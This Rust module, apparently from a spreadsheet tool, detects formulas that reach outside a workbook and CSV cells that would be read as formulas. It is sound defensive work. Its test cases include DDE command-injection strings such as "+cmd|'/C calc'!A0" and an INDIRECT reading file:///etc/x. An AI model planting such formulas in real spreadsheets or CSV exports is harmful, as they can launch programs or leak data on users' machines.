//! The formulas that take something out of the document, or bring something in: from the network, from other
//! workbooks or from other programs. Whoever writes a formula for somebody else asks here first, once it is
//! as the file will have it: before that, the same function can be typed in many ways.
use crate::functions::{tokens, Token};
use crate::{Formula, Sheet, Workbook};

const OUT: [&str; 14] = ["WEBSERVICE", "IMAGE", "RTD", "DDE", "CALL", "REGISTER", "REGISTER.ID", "EXEC", "SQL.REQUEST", "IMPORTDATA", "IMPORTXML", "IMPORTHTML", "IMPORTFEED", "IMPORTRANGE"];

/// What a formula of the file (without `=`) has to go out with, in capitals.
pub fn reaches(f: &str) -> Option<&'static str> {
    // Most formulas have none of it, and looking for it costs less than reading them.
    let up = f.to_ascii_uppercase();
    if !(up.contains(['|']) || up.contains("INDIRECT") || OUT.iter().any(|o| up.contains(o))) {
        return None;
    }
    let v = tokens(f);
    let called = |t: &Token| {
        let Token::Ident(n) = t else { return None };
        // A sheet, or a column of a table: neither of them is a function.
        if n.starts_with('\'') || n.ends_with('!') {
            return None;
        }
        let n = n.split('[').next().unwrap_or_default().to_ascii_uppercase();
        // Whatever is written before the name (`_xlfn.`, `_xleta.`, `ORG.LIBREOFFICE.`, as many times as it is).
        // Without parentheses too: MAP and the like take the name alone.
        OUT.into_iter().find(|o| n.strip_suffix(o).is_some_and(|p| p.is_empty() || p.ends_with('.')))
    };
    if let Some(o) = v.iter().find_map(called) {
        return Some(o);
    }
    // `program|'file'!item`, which is DDE.
    if v.contains(&Token::Op("|")) {
        return Some("DDE");
    }
    let at = v.iter().enumerate().filter(|(i, t)| matches!(t, Token::Ident(n) if n.to_ascii_uppercase().ends_with("INDIRECT")) && v.get(i + 1) == Some(&Token::Op("(")));
    at.map(|x| x.0).any(|i| other_book(&v[i + 1..])).then_some("INDIRECT")
}
/// Whether the texts of an INDIRECT, from its parenthesis on, name another workbook.
fn other_book(v: &[Token]) -> bool {
    let (mut open, mut said) = (0, String::new());
    for t in v {
        match t {
            Token::Op("(") => open += 1,
            Token::Op(")") => open -= 1,
            Token::Str(s) => said.push_str(&s[1..s.len().max(2) - 1]),
            _ => {}
        }
        if open == 0 {
            break;
        }
    }
    let low = said.to_ascii_lowercase();
    // `[book]sheet!A1`; the columns of a table have brackets and nothing after them.
    let book = low.find('[').and_then(|i| low[i..].find(']').map(|j| i + j)).is_some_and(|i| low[i..].contains('!'));
    book || ["://", "file:", r"\\", "'#", "#$"].iter().any(|x| low.contains(x))
}
impl Sheet {
    fn outward(&self) -> usize {
        // Those that share a formula all have the same functions.
        let shared: std::collections::HashSet<u32> = self.bases.iter().filter(|b| reaches(&b.1 .2).is_some()).map(|b| *b.0).collect();
        let cells = self.formulas.iter().filter(|(_, _, x)| match x {
            Formula::Own(t) => reaches(t).is_some(),
            Formula::Shared(on) => shared.contains(on),
        });
        let rules = self.conditional.iter().flat_map(|c| c.def.formulas.iter().chain(c.def.limits.iter().map(|l| &l.value)));
        cells.count() + rules.chain(self.validations.iter().flat_map(|v| [&v.f1, &v.f2])).filter(|f| reaches(f).is_some()).count()
    }
}
/// How many formulas of a workbook go out: of its cells, names, validations and conditional formats.
pub fn count(l: &Workbook) -> usize {
    l.sheets.iter().map(|h| h.outward()).sum::<usize>() + l.names.iter().filter(|n| reaches(&n.formula).is_some()).count()
}

/// Whether a program that opens a CSV could take this text of a cell for a formula. One of a telephone, a dash
/// or anything else without letters does nothing.
pub fn like_formula(t: &str) -> bool {
    let t = t.trim_start_matches(|c: char| c.is_whitespace() || c.is_control());
    t.starts_with(['=', '+', '-', '@', '＝', '＋', '－', '＠']) && t.parse::<f64>().is_err() && t.contains(|c: char| c.is_alphabetic() || c == '|' || c == '!')
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn what_goes_out() {
        for f in [
            "WEBSERVICE(\"http://a/\"&A1)", "1+webservice (A1)", "_xlfn.WEBSERVICE(A1)", "_xlfn._xlws.WEBSERVICE(A1)", "_xlfn._xlfn.WEBSERVICE(A1)",
            "ORG.LIBREOFFICE.WEBSERVICE(A1)", "_xlfn.ORG.OPENOFFICE.WEBSERVICE(A1)", "COM.MICROSOFT.WEBSERVICE(A1)", "MAP(A1:A2,_xleta.WEBSERVICE)", "MAP(A1:A2,WEBSERVICE)",
            "'x\"y'!A1&WEBSERVICE(A1)", "\"\"&WEBSERVICE(A1)&\"\"", "IF(1,RTD(\"a\",\"b\"))", "CALL(\"a\",\"b\")", "REGISTER.ID(\"a\",\"b\")", "_xlfn.IMAGE(A1)", "DDE(\"a\",\"b\")", "cmd|'/C x'!A0",
            "IMPORTDATA(A1)", "IMPORTXML(A1,B1)", "IMPORTHTML(A1,B1,1)", "IMPORTFEED(A1)", "IMPORTRANGE(A1,B1)",
            "INDIRECT(\"'file:///etc/x'#$Sheet1.A1\")", "INDIRECT(\"[a.xlsx]S!A1\")", "INDIRECT(\"'\\\\h\\s\\[\"&A1&\".xlsx]S'!A1\")", "SUM(indirect(\"http://h/a.ods\"))",
        ] {
            assert!(reaches(f).is_some(), "{f}");
        }
        for f in ["SUM(A1:A3)", "\"WEBSERVICE(\"&A1", "MYIMAGE(1)", "Image!A1+1", "'WEBSERVICE'!A1", "Table1[Image]", "INDIRECT(\"Table1[Col]\")", "INDIRECT(\"A\"&B1)", "INDIRECT(\"S!A1\")&\"[x]!\"", "HYPERLINK(\"http://a/\",\"b\")", ""] {
            assert_eq!(reaches(f), None, "{f}");
        }
    }
    #[test]
    fn texts_that_a_csv_would_make_formulas() {
        for t in ["=WEBSERVICE(A1)", " =a1", "\t@SUM(1)", "+cmd|'/C calc'!A0", "-a", "=1|2"] {
            assert!(like_formula(t), "{t}");
        }
        for t in ["-3", "+1.5e3", "-", "+34 600 123 456", "a=b", "", "'=A1"] {
            assert!(!like_formula(t), "{t}");
        }
    }
}
